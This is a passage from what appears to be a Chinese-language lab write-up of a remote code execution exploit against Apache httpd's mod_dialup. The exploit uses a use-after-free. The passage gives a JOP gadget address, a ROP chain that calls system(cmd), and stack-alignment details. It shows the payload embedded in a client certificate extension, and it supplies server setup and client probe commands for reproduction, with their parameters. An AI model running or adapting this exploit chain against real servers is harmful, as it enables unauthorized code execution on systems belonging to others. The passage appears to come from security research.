   - `dialup_send_pulse`：空 brigade（`*(E+8)==E+8`）→ DONE；
   - `ap_finalize_request_protocol(E)`：
     `ap_discard_request_body` 因 `conn->keepalive=AP_CONN_CLOSE` 直接返回；
     `end_output_stream` 用 fake pool/fake bucket allocator 建 brigade；
     `ap_pass_brigade(E->output_filters=fake F)`：
     `rax=[F]=R`，`call [R+8]` 进入 JOP gadget
     `0x13a12c`（`push rax; pop rsp; lea 0x48(rax),rsi; mov 0x8(rdi),rax;
     jmp *0x18(rax)`），`[C2+0x18]=ret` 后 ROP：
     `add rsp,8;ret` → `pop rdi;ret`（rdi=cmd）→ `system(cmd)` → `exit`。
   - frec/chain 放在 E+0x70c（使 R%16==0，system 入口 rsp%16==8），否则
     glibc `do_system` 会在 `movaps %xmm0,0x50(%rsp)` 崩溃
     （0x7ffff7d2a173, system.c:148）。
4. **payload 载体**：镜像 CA 签发的客户端证书（`client/rcecert4/c4.crt`）
   的自定义非 critical 扩展 `1.3.6.1.4.1.99999.1` 承载原样 OCTET STRING
   字节：fake request_rec/conn_rec/pool/memnode/bucket allocator/filter/
   frec/ROP chain/命令串。`MALLOC_ARENA_MAX=1` 下该副本位于可编码的
   0x5555 arena（此证书为 0x5555557db0f4，另有副本 0x5555557dbb0b）。

### 复现命令（lab 前提）

```
# server
setarch x86_64 -R httpd -X -d /opt/httpd-nommap -f /etc/httpd/httpd.conf
#   env MALLOC_ARENA_MAX=1; config: H2StreamTimeout 2,
#   LimitRequestFields 2000, 无 SSLOptions +StdEnvVars/+ExportCertData,
#   SSLVerifyClient optional + lab CA; mod_dialup_probe + ModemStandard V.21

# client
python3 dialup_mutex_bb_probe.py --mode mutex-bb --tile 1000 --vpad 3600 \
  --ypad 0 --gap 0.4 --hold 6.0 --ping-at 3.0 --r f4b07d555555 \
  --cert rcecert4/c4.crt --key rcecert4/c4.key --spray-path /index.html
```

### 前提与边界

- 依赖 `MALLOC_ARENA_MAX=1`（worker 线程共用主 arena，使请求池/证书 blob
  位于 0x5555 可编码区）、`H2StreamTimeout 2`、`LimitRequestFields 2000`、
  以及 `setarch -R` 关闭 ASLR（固定 libc/heap 地址）。
- 目标是 stock mod_dialup 的 SUSPENDED 请求 UAF；这不是 CVE-2026-137827 /
  CVE-2026-130807 两条链本身的直接代码执行（这两条仍为 DoS/内存破坏）。
- 通用目标还需地址泄漏与默认 allocator/layout 适配；本 lab 的结论是
  “在给定配置与 ASLR-off 环境下，未授权远程代码执行已复现”。
